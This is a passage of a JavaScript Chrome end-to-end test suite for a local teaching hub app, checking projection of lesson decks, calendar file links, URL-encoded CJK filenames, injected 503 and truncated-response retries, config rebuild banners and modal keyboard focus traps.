    // Pressing H while blacked out clears blackout AND returns to Cover cleanly.
    await chrome.client.evaluate(`document.dispatchEvent(new KeyboardEvent('keydown', { key: 'B', bubbles: true, cancelable: true }))`);
    await waitUntil(`document.body.classList.contains('stage-blackout')`);
    await chrome.client.evaluate(`document.dispatchEvent(new KeyboardEvent('keydown', { key: 'h', bubbles: true, cancelable: true }))`);
    await waitUntil(`!document.body.classList.contains('stage-present') && !document.body.classList.contains('stage-blackout')`);
    const pausedCover = await chrome.client.evaluate(`({
      status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
      startText: document.getElementById('start-label')?.textContent || '',
      hasPausedPill: Boolean(document.querySelector('#lesson-directory .lesson-item.active .mini-tag.paused')),
      blackoutCleared: !document.body.classList.contains('stage-blackout')
    })`);
    assert.equal(pausedCover.status, 'paused');
    assert.equal(pausedCover.hasPausedPill, true);
    assert.equal(pausedCover.blackoutCleared, true);

    // 5. Bilingual EN toggle translates Cover cleanly without layout error.
    await chrome.client.evaluate(`document.getElementById('btn-lang')?.click()`);
    await waitUntil(`document.getElementById('start-label')?.textContent === 'Resume'`);
    const enCheck = await chrome.client.evaluate(`({
      startText: document.getElementById('start-label')?.textContent || '',
      wsText: document.getElementById('handout-label')?.textContent || '',
      calText: document.getElementById('calendar-label')?.textContent || '',
      folderText: document.getElementById('folder-label')?.textContent || ''
    })`);
    assert.equal(enCheck.startText, 'Resume');
    assert.equal(enCheck.wsText, 'Worksheet');
    assert.equal(enCheck.calText, 'Calendar');
    assert.equal(enCheck.folderText, 'Folder');

    // 6. Clicking Calendar quick link lands directly on Day View for 2026-09-07 with CALC1-L01 AB U1 slides & worksheets!
    await chrome.client.evaluate(`document.getElementById('btn-calendar')?.click()`);
    await waitUntil(`location.pathname === '/' && (document.querySelector('#view .day-bar h2')?.textContent || '').includes('2026-09-07')`);
    const dayLocate = await chrome.client.evaluate(`({
      heading: document.querySelector('#view .day-bar h2')?.textContent || '',
      viewText: document.getElementById('view')?.textContent || ''
    })`);
    assert.ok(dayLocate.heading.includes('2026-09-07'));
    assert.ok(dayLocate.viewText.includes('CALC1-L01_Limits_Homework_Student.pdf'));
    assert.ok(dayLocate.viewText.includes('CALC1-L01_Limits_Student.pdf'));

    // 7. Step 4 R2 P1-3: open CALC1-L02 (2026-09-09 Derivatives as Instantaneous Rates), click its linked practice PDF, and verify actual opened PDF matches Derivatives/Rate of Change (not Limit Laws).
    await navigateAndWait(chrome.client, `${baseUrl}/?view=day&date=2026-09-09`);
    await waitUntil(`(document.querySelector('#view .day-bar h2')?.textContent || '').includes('2026-09-09')`);
    await chrome.client.evaluate(`(() => {
      const el = Array.from(document.querySelectorAll('#view .f')).find(node => (node.getAttribute('title') || '').includes('CALC1-L02_Derivatives_Practice.pdf'));
      el?.click();
    })()`);
    await waitUntil(`document.getElementById('file-inspector')?.classList.contains('show')`);
    const l02Day = await chrome.client.evaluate(`(() => {
      const a = document.querySelector('#file-inspector a[href*="/api/file"]');
      return {
        text: document.getElementById('view')?.textContent || '',
        inspectorText: document.getElementById('file-inspector')?.textContent || '',
        href: a ? a.getAttribute('href') : ''
      };
    })()`);
    assert.ok(l02Day.text.includes('Derivatives as Instantaneous Rates'));
    assert.ok(l02Day.inspectorText.includes('CALC1-L02_Derivatives_Practice.pdf'));
    assert.ok(l02Day.href.includes('CALC1-L02_Derivatives_Practice.pdf'));
    const l02PdfResp = await fetch(`${baseUrl}${l02Day.href}`);
    assert.equal(l02PdfResp.status, 200);
    const l02PdfBuf = Buffer.from(await l02PdfResp.arrayBuffer()).toString('latin1');
    assert.ok(l02PdfBuf.includes('Average and Instantaneous Rate of Change'));
    assert.ok(l02PdfBuf.includes('Unit 2 Lesson 1 Derivatives Practice'));
    assert.equal(l02PdfBuf.includes('Limit Laws'), false);

    // 8. Calendar week & day views for Physics I: clicking PHYS1-L01 on Calendar prefers the 2-page PDF worksheet,
    // and clicking Markdown notes serves inline text/plain; charset=utf-8 (never text/markdown download trap).
    await navigateAndWait(chrome.client, `${baseUrl}/?view=cal`);
    await waitUntil(`Boolean(document.querySelector('#view .grp[data-lesson-id="PHYS1-L01"] .pill'))`);
    await chrome.client.evaluate(`document.querySelector('#view .grp[data-lesson-id="PHYS1-L01"] .pill')?.click()`);
    await waitUntil(`document.getElementById('file-inspector')?.classList.contains('show')`);
    const physCalPick = await chrome.client.evaluate(`(() => {
      const a = document.querySelector('#file-inspector a[href*="/api/file"]');
      return {
        name: document.getElementById('fi-name')?.textContent || '',
        href: a ? a.getAttribute('href') : ''
      };
    })()`);
    assert.equal(physCalPick.name, 'PHYS1-L01_Kinematics_Student.pdf');
    assert.ok(physCalPick.href.includes('PHYS1-L01_Kinematics_Student.pdf'));
    const physCalPdfResp = await fetch(`${baseUrl}${physCalPick.href}`);
    assert.equal(physCalPdfResp.status, 200);
    assert.equal(physCalPdfResp.headers.get('content-type'), 'application/pdf');

    await navigateAndWait(chrome.client, `${baseUrl}/?view=day&date=2026-09-08`);
    await waitUntil(`(document.querySelector('#view .day-bar h2')?.textContent || '').includes('2026-09-08')`);
    await chrome.client.evaluate(`(() => {
      const el = Array.from(document.querySelectorAll('#view .f')).find(node => (node.getAttribute('title') || '').includes('PHYS1-L01_Kinematics_Booklet_Student_v2.md'));
      el?.click();
    })()`);
    await waitUntil(`document.getElementById('file-inspector')?.classList.contains('show')`);
    const physMdHref = await chrome.client.evaluate(`document.querySelector('#file-inspector a[href*="/api/file"]')?.getAttribute('href') || ''`);
    assert.ok(physMdHref.includes('PHYS1-L01_Kinematics_Booklet_Student_v2.md'));
    const physMdResp = await fetch(`${baseUrl}${physMdHref}`);
    assert.equal(physMdResp.status, 200);
    assert.equal(physMdResp.headers.get('content-type'), 'text/plain; charset=utf-8');
    assert.ok((physMdResp.headers.get('content-disposition') || '').includes('inline'));

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in Step 4 E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Step 4 R4): space & CJK entry filenames succeed while 503 and truncated 200 stay blocked and retryable', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-step4-r4-e2e-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    const spaceDir = path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01_space');
    const cjkDir = path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L02_cjk');
    fs.mkdirSync(spaceDir, { recursive: true });
    fs.mkdirSync(cjkDir, { recursive: true });

    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'calc1.csv'),
      [
        'lesson_id,date,period,title,kind,topics,notes',
        'CALC1-L01,2026-09-07,P1,Continuity With Space Entry,lesson,1.2,Space filename test',
        'CALC1-L02,2026-09-09,P1,Continuity With Chinese Entry,lesson,1.3,Chinese filename test'
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify(
        {
          schema_version: 'teachinghub-config-1',
          workspace_name: 'Step4 R4 URL Encoding Workspace',
          locale: 'zh-CN',
          server: { host: '127.0.0.1', port: 0 },
          courses: [
            {
              id: 'CALC1',
              name: 'Calculus I',
              short: 'Calc I',
              color: '#2C5D82',
              root: 'courses/Calculus_I',
              schedule: { format: 'csv', path: 'schedules/calc1.csv' }
            }
          ],
          projection: {
            enabled: true,
            static_only: true,
            allow_sandboxed_active_decks: false,
            decks_glob: 'courses/*/projection/*/BUILD.json'
          }
        },
        null,
        2
      ),
      'utf8'
    );
    fs.writeFileSync(
      path.join(spaceDir, 'BUILD.json'),
      JSON.stringify({ title: 'Continuity Lesson (Space Entry)', lesson_id: 'CALC1-L01', entry_html: 'Continuity lesson.html' }),
      'utf8'
    );
    fs.writeFileSync(
      path.join(spaceDir, 'Continuity lesson.html'),
      '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Space Entry</title></head><body><h1>Space Entry Continuity Deck</h1><p>Verified static projection content with spaces in entry filename.</p></body></html>',
      'utf8'
    );
    fs.writeFileSync(
      path.join(cjkDir, 'BUILD.json'),
      JSON.stringify({ title: '微积分连续性课件', lesson_id: 'CALC1-L02', entry_html: '微积分 连续性课件.html' }),
      'utf8'
    );
    fs.writeFileSync(
      path.join(cjkDir, '微积分 连续性课件.html'),
      '<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><title>中文课件</title></head><body><h1>中文连续性演示课件</h1><p>包含中文与空格入口文件名的静态投屏内容。</p></body></html>',
      'utf8'
    );

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());

    const pageErrors = [];
    let allowInjected503 = false;
    chrome.client.on('Runtime.exceptionThrown', (params) => {
      pageErrors.push(JSON.stringify(params.exceptionDetails || params));
    });
    chrome.client.on('Log.entryAdded', (params) => {
      if (params.entry && params.entry.level === 'error') {
        const entryUrl = String(params.entry.url || '');
        const entryText = String(params.entry.text || '');
        if (allowInjected503 && entryUrl.includes(`127.0.0.1:${hub.stagePort}/s/`) && entryText.includes('503')) {
          return;
        }
        pageErrors.push(JSON.stringify(params.entry));
      }
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const start = Date.now();
      let last;
      while (Date.now() - start < timeoutMs) {
        last = await chrome.client.evaluate(expr);
        if (last) return last;
        await sleep(80);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    await navigateAndWait(chrome.client, `${baseUrl}/projection`);
    await waitUntil(`document.querySelectorAll('#lesson-directory .lesson-item').length === 2`);

    // 1. Entry filename with SPACE ("Continuity lesson.html") -> ready, Start enters stage cleanly with sandbox="".
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);
    const spaceState = await chrome.client.evaluate(`(() => {
      document.getElementById('btn-start')?.click();
      return {
        inStagePresent: document.body.classList.contains('stage-present'),
        sandbox: document.getElementById('stage-frame')?.getAttribute('sandbox'),
        src: document.getElementById('stage-frame')?.getAttribute('src') || ''
      };
    })()`);
    assert.equal(spaceState.inStagePresent, true);
    assert.equal(spaceState.sandbox, '');
    assert.ok(spaceState.src.endsWith('/Continuity%20lesson.html'), spaceState.src);
    const spaceHtml = await (await fetch(spaceState.src)).text();
    assert.ok(spaceHtml.includes('Space Entry Continuity Deck'));
    await chrome.client.evaluate(`document.getElementById('thHomeBtn')?.click()`);
    await waitUntil(`!document.body.classList.contains('stage-present')`);

    // 2. Entry filename with CHINESE + SPACE ("微积分 连续性课件.html") -> ready, Enter enters stage with ONLY current deck!
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L02"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L02'`);
    const cjkState = await chrome.client.evaluate(`(() => {
      document.body.focus();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      return {
        inStagePresent: document.body.classList.contains('stage-present'),
        sandbox: document.getElementById('stage-frame')?.getAttribute('sandbox'),
        src: document.getElementById('stage-frame')?.getAttribute('src') || ''
      };
    })()`);
    assert.equal(cjkState.inStagePresent, true);
    assert.equal(cjkState.sandbox, '');
    assert.ok(cjkState.src.endsWith('/%E5%BE%AE%E7%A7%AF%E5%88%86%20%E8%BF%9E%E7%BB%AD%E6%80%A7%E8%AF%BE%E4%BB%B6.html'), cjkState.src);
    const cjkHtml = await (await fetch(cjkState.src)).text();
    assert.ok(cjkHtml.includes('中文连续性演示课件'));
    assert.equal(cjkHtml.includes('Space Entry Continuity Deck'), false);
    await chrome.client.evaluate(`document.getElementById('thHomeBtn')?.click()`);
    await waitUntil(`!document.body.classList.contains('stage-present')`);

    // 3. Inject HTTP 503 AND truncated 200 on CALC1-L01 ("Continuity lesson.html") -> both stay blocked & retryable;
    //    after recovery, Retry projects ONLY CALC1-L01 without falling back to CALC1-L02.
    let mode = 'off';
    const onPaused = (params) => {
      if (mode === '503') {
        chrome.client.send('Fetch.fulfillRequest', {
          requestId: params.requestId,
          responseCode: 503,
          responseHeaders: [{ name: 'Content-Type', value: 'text/html; charset=utf-8' }],
          body: Buffer.from('<h1>503</h1>').toString('base64')
        }).catch(() => {});
      } else if (mode === 'truncate') {
        // Even with HTTP 200 + Timing-Allow-Origin, a truncated body fails entry_bytes verification!
        chrome.client.send('Fetch.fulfillRequest', {
          requestId: params.requestId,
          responseCode: 200,
          responseHeaders: [
            { name: 'Content-Type', value: 'text/html; charset=utf-8' },
            { name: 'Timing-Allow-Origin', value: `http://127.0.0.1:${hub.hubPort}` }
          ],
          body: Buffer.from('<!doctype html><html><h1').toString('base64')
        }).catch(() => {});
      } else {
        chrome.client.send('Fetch.continueRequest', { requestId: params.requestId }).catch(() => {});
      }
    };
    chrome.client.on('Fetch.requestPaused', onPaused);
    try {
      allowInjected503 = true;
      mode = '503';
      await chrome.client.send('Fetch.enable', {
        patterns: [{ urlPattern: `http://127.0.0.1:${hub.stagePort}/s/*`, requestStage: 'Request' }]
      });
      await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'error'`);
      const blocked503 = await chrome.client.evaluate(`(() => {
        document.getElementById('btn-start')?.click();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          title: document.getElementById('active-lesson-title')?.textContent || '',
          hasFrame: Boolean(document.getElementById('stage-frame')),
          startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
          inStagePresent: document.body.classList.contains('stage-present'),
          retryVisible: getComputedStyle(document.getElementById('empty-actions')).display !== 'none'
        };
      })()`);
      assert.ok(blocked503.title.includes('Continuity With Space Entry'));
      assert.equal(blocked503.hasFrame, false);
      assert.equal(blocked503.startDisabled, true);
      assert.equal(blocked503.inStagePresent, false);
      assert.equal(blocked503.retryVisible, true);

      // Truncated HTTP 200 response at Response stage (stage_server sent full 200, wire truncated body).
      allowInjected503 = false;
      mode = 'truncate';
      await chrome.client.send('Fetch.enable', {
        patterns: [{ urlPattern: `http://127.0.0.1:${hub.stagePort}/s/*`, requestStage: 'Response' }]
      });
      await chrome.client.evaluate(`document.getElementById('btn-stage-retry')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'error' && document.getElementById('empty-stage')?.textContent.includes('DELIVERED_BODY_MISMATCH')`);
      const blockedTrunc = await chrome.client.evaluate(`(() => {
        document.getElementById('btn-start')?.click();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          title: document.getElementById('active-lesson-title')?.textContent || '',
          hasFrame: Boolean(document.getElementById('stage-frame')),
          startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
          inStagePresent: document.body.classList.contains('stage-present'),
          retryVisible: getComputedStyle(document.getElementById('empty-actions')).display !== 'none'
        };
      })()`);
      assert.ok(blockedTrunc.title.includes('Continuity With Space Entry'));
      assert.equal(blockedTrunc.hasFrame, false);
      assert.equal(blockedTrunc.startDisabled, true);
      assert.equal(blockedTrunc.inStagePresent, false);
      assert.equal(blockedTrunc.retryVisible, true);

      // Recover and click Retry -> CALC1-L01 succeeds with strict sandbox="".
      mode = 'off';
      await chrome.client.send('Fetch.disable');
      await chrome.client.evaluate(`document.getElementById('btn-stage-retry')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);
      const recovered = await chrome.client.evaluate(`(() => {
        document.body.focus();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          inStagePresent: document.body.classList.contains('stage-present'),
          frameLesson: document.getElementById('stage-frame')?.getAttribute('data-lesson-key') || '',
          sandbox: document.getElementById('stage-frame')?.getAttribute('sandbox'),
          src: document.getElementById('stage-frame')?.getAttribute('src') || ''
        };
      })()`);
      assert.equal(recovered.inStagePresent, true);
      assert.equal(recovered.frameLesson, 'CALC1::CALC1-L01');
      assert.equal(recovered.sandbox, '');
      assert.ok(recovered.src.endsWith('/Continuity%20lesson.html'));
    } finally {
      mode = 'off';
      allowInjected503 = false;
      await chrome.client.send('Fetch.disable').catch(() => {});
    }

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in Step 4 R4 E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Daily-Use Patch): config-only stale banner + rebuild convergence & keyboard-only modal focus trap/restore', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-e2e-daily-'));
    register(() => fs.rmSync(wsDir, { recursive: true, force: true }));
    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets'), { recursive: true });
    const now = new Date();
    const todayIso = `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, '0')}-${String(now.getDate()).padStart(2, '0')}`;
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'calc1.csv'),
      `lesson_id,date,period,start_time,end_time,title,kind,topics,notes\nCALC1-L01,${todayIso},P1,08:30,09:20,Limits Intro,lesson,1.1,Notes\n`,
      'utf8'
    );
    const cfgPath = path.join(wsDir, 'teachinghub.json');
    const cfgObj = {
      schema_version: 'teachinghub-config-1',
      workspace_name: 'Daily Use Verification Workspace',
      locale: 'en',
      server: { host: '127.0.0.1', port: 0 },
      courses: [
        {
          id: 'CALC1',
          name: 'Course 1',
          short: 'C1',
          color: '#2C5D82',
          root: 'courses/Calculus_I',
          schedule: { format: 'csv', path: 'schedules/calc1.csv' },
          topics: { '1.1': 'Limits' }
        }
      ],
      calendar: { hide_ordinary_weekends: false }
    };
    fs.writeFileSync(cfgPath, JSON.stringify(cfgObj, null, 2) + '\n', 'utf8');

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await new Promise((r) => setTimeout(r, 80));
      }
      throw new Error(`waitUntil timed out for: ${expr} (last=${JSON.stringify(last)})`);
    };

    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`Boolean(document.querySelector('.calfb[data-course-id="CALC1"][data-lesson-id="CALC1-L01"]'))`);

    // 1. Config-only rename -> home stale check surfaces rebuild warning, rebuild converges to Renamed Course.
    cfgObj.courses[0].name = 'Renamed Course';
    fs.writeFileSync(cfgPath, JSON.stringify(cfgObj, null, 2) + '\n', 'utf8');
    await chrome.client.evaluate(`checkStale(true)`);
    await waitUntil(`document.getElementById('stale')?.textContent.includes('Configuration changed') && document.getElementById('rebuild')?.classList.contains('stale')`);
    await chrome.client.evaluate(`document.getElementById('rebuild').click()`);
    await waitUntil(`document.getElementById('stale')?.textContent.trim() === '' && !document.getElementById('rebuild')?.classList.contains('stale')`);
    const courseNameAfter = await chrome.client.evaluate(`(async () => (await (await fetch('/api/index')).json()).courses[0].name)()`);
    assert.equal(courseNameAfter, 'Renamed Course');

    // 2. Keyboard-only lesson feedback modal (#fbmodal): focus enters modal, Tab/Shift+Tab stay trapped, Ctrl/Cmd+K blocked, Esc restores trigger focus.
    await chrome.client.evaluate(`(() => {
      const btn = document.querySelector('.calfb[data-course-id="CALC1"][data-lesson-id="CALC1-L01"]');
      btn.focus();
      btn.click();
    })()`);
    await waitUntil(`document.getElementById('fbmodal')?.classList.contains('show')`);
    const fbFocusCheck = await chrome.client.evaluate(`(() => {
      const modal = document.getElementById('fbmodal');
      const initialInside = modal.contains(document.activeElement);
      const list = focusableInModal(modal);
      // Shift+Tab from first wraps to last; Tab from last wraps to first.
      list[0].focus();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Tab', shiftKey: true, bubbles: true, cancelable: true }));
      const wrappedBackInside = modal.contains(document.activeElement) && document.activeElement === list[list.length - 1];
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Tab', bubbles: true, cancelable: true }));
      const wrappedFwdInside = modal.contains(document.activeElement) && document.activeElement === list[0];
      // Ctrl+K and Meta+K must NOT steal focus to #q.
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'k', ctrlKey: true, bubbles: true, cancelable: true }));
      const afterCtrlK = document.activeElement && document.activeElement.id;
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'k', metaKey: true, bubbles: true, cancelable: true }));
      const afterMetaK = document.activeElement && document.activeElement.id;
      // Esc closes clean modal and restores focus to original .calfb trigger.
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }));
      const closed = !modal.classList.contains('show');
      const restored = document.activeElement && document.activeElement.classList.contains('calfb') && document.activeElement.dataset.lessonId === 'CALC1-L01';
      return { initialInside, wrappedBackInside, wrappedFwdInside, afterCtrlK, afterMetaK, closed, restored };
    })()`);
    assert.equal(fbFocusCheck.initialInside, true);
    assert.equal(fbFocusCheck.wrappedBackInside, true);
    assert.equal(fbFocusCheck.wrappedFwdInside, true);
    assert.notEqual(fbFocusCheck.afterCtrlK, 'q');
    assert.notEqual(fbFocusCheck.afterMetaK, 'q');
    assert.equal(fbFocusCheck.closed, true);
    assert.equal(fbFocusCheck.restored, true);

    // 3. Keyboard-only course general feedback modal (#gfmodal): open from menu -> focus inside -> Ctrl+K blocked -> Esc restores #gf-menu-trigger.
    await chrome.client.evaluate(`(() => {
      document.getElementById('gf-menu-trigger').click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('[data-gf-course="CALC1"]'))`);
    await chrome.client.evaluate(`(() => {
      const item = document.querySelector('[data-gf-course="CALC1"]');
      item.focus();
      item.click();
    })()`);
    await waitUntil(`document.getElementById('gfmodal')?.classList.contains('show')`);
    const gfFocusCheck = await chrome.client.evaluate(`(() => {
      const modal = document.getElementById('gfmodal');
      const initialInside = modal.contains(document.activeElement);
      const list = focusableInModal(modal);
      list[0].focus();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Tab', shiftKey: true, bubbles: true, cancelable: true }));
      const wrappedBack = modal.contains(document.activeElement) && document.activeElement === list[list.length - 1];
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'k', ctrlKey: true, bubbles: true, cancelable: true }));
      const afterCtrlK = document.activeElement && document.activeElement.id;
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }));
      return {
        initialInside,
        wrappedBack,
        afterCtrlK,
        closed: !modal.classList.contains('show'),
        restoredId: document.activeElement && document.activeElement.id
      };
    })()`);
    assert.equal(gfFocusCheck.initialInside, true);
    assert.equal(gfFocusCheck.wrappedBack, true);
    assert.notEqual(gfFocusCheck.afterCtrlK, 'q');
    assert.equal(gfFocusCheck.closed, true);
    assert.equal(gfFocusCheck.restoredId, 'gf-menu-trigger');

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in Daily-Use Patch E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Deep Audit P2-1): enabling projection after startup shows restart-required banner on "/" and "/projection" instead of "No deck"', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-e2e-p2-restart-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01'), { recursive: true });
    const now = new Date();
    const todayIso = `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, '0')}-${String(now.getDate()).padStart(2, '0')}`;
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'calc1.csv'),
      `lesson_id,date,period,start_time,end_time,title,kind,topics,notes\nCALC1-L01,${todayIso},P2,08:30,09:20,Limits Intro,lesson,1.1,Notes\n`,
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01', 'deck.html'),
      '<!doctype html><html><body><h1>Synthetic Limits Deck</h1></body></html>\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'Calculus_I', 'projection', 'L01', 'BUILD.json'),
      JSON.stringify({
        schema_version: 'teachinghub-deck-1',
        course_id: 'CALC1',
        lesson_id: 'CALC1-L01',
        title: 'Limits Intro Deck',
        entry: 'deck.html'
      }, null, 2) + '\n',
      'utf8'
    );

    const cfgPath = path.join(wsDir, 'teachinghub.json');
    const cfgObj = {
      schema_version: 'teachinghub-config-1',
      workspace_name: 'Restart Banner E2E Workspace',
      locale: 'en',
      server: { host: '127.0.0.1', port: 0 },
      courses: [
        {
          id: 'CALC1',
          name: 'Calculus I',
          short: 'Calc I',
          color: '#2C5D82',
          root: 'courses/Calculus_I',
          schedule: { format: 'csv', path: 'schedules/calc1.csv' },
          topics: { '1.1': 'Limits' }
        }
      ],
      projection: { enabled: false, static_only: true }
    };
    fs.writeFileSync(cfgPath, JSON.stringify(cfgObj, null, 2) + '\n', 'utf8');

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await new Promise((r) => setTimeout(r, 80));
      }
      throw new Error(`waitUntil timed out for: ${expr} (last=${JSON.stringify(last)})`);
    };

    // 1. Open "/" with projection.enabled=false -> enable it on disk -> checkStale + click Rebuild.
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`Boolean(document.getElementById('rebuild'))`);
    cfgObj.projection.enabled = true;
    fs.writeFileSync(cfgPath, JSON.stringify(cfgObj, null, 2) + '\n', 'utf8');
    await chrome.client.evaluate(`checkStale(true)`);
    await waitUntil(`Boolean(document.querySelector('#stale [data-restart-required="1"]'))`);
    await chrome.client.evaluate(`document.getElementById('rebuild').click()`);
    // After rebuild finishes (no longer .busy or .stale), index is fresh yet the restart-required banner MUST stay visible!
    await waitUntil(`!document.getElementById('rebuild')?.classList.contains('busy') && !document.getElementById('rebuild')?.classList.contains('stale') && Boolean(document.querySelector('#stale [data-restart-required="1"]')) && !document.querySelector('#stale')?.textContent.includes('Configuration changed')`);
    const homeBanner = await chrome.client.evaluate(`document.getElementById('stale')?.textContent || ''`);
    assert.ok(homeBanner.includes('Restart required') || homeBanner.includes('重启'), homeBanner);

    // 2. Open "/projection" -> MUST show restart_required badge & guidance, NEVER "No deck" / "无课件"!
    await navigateAndWait(chrome.client, `${baseUrl}/projection`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'restart_required'`);
    const projState = await chrome.client.evaluate(`({
      badgeState: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
      restartPillVisible: document.getElementById('stage-restart-badge')?.style.display !== 'none',
      startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
      emptyText: document.getElementById('empty-stage')?.textContent || '',
      railText: document.getElementById('lesson-directory')?.textContent || '',
      selectText: document.getElementById('deck-select')?.textContent || ''
    })`);
    assert.equal(projState.badgeState, 'restart_required');
    assert.equal(projState.restartPillVisible, true);
    assert.equal(projState.startDisabled, true);
    assert.ok(projState.emptyText.includes('Restart') || projState.emptyText.includes('重启'), projState.emptyText);
    assert.ok(!projState.emptyText.includes('No offline projection deck'), projState.emptyText);
    assert.ok(!projState.emptyText.includes('尚未关联可投屏的离线课件'), projState.emptyText);
    assert.ok(projState.railText.includes('Restart') || projState.railText.includes('重启'), projState.railText);
    assert.ok(!projState.selectText.includes('No deck') && !projState.selectText.includes('无课件'), projState.selectText);

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in P2-1 Chrome E2E, got: ${pageErrors.join('; ')}`);
  });
});
}

module.exports = {
  withCleanup,
  stopProcess,
  CDPClient,
  launchChrome,
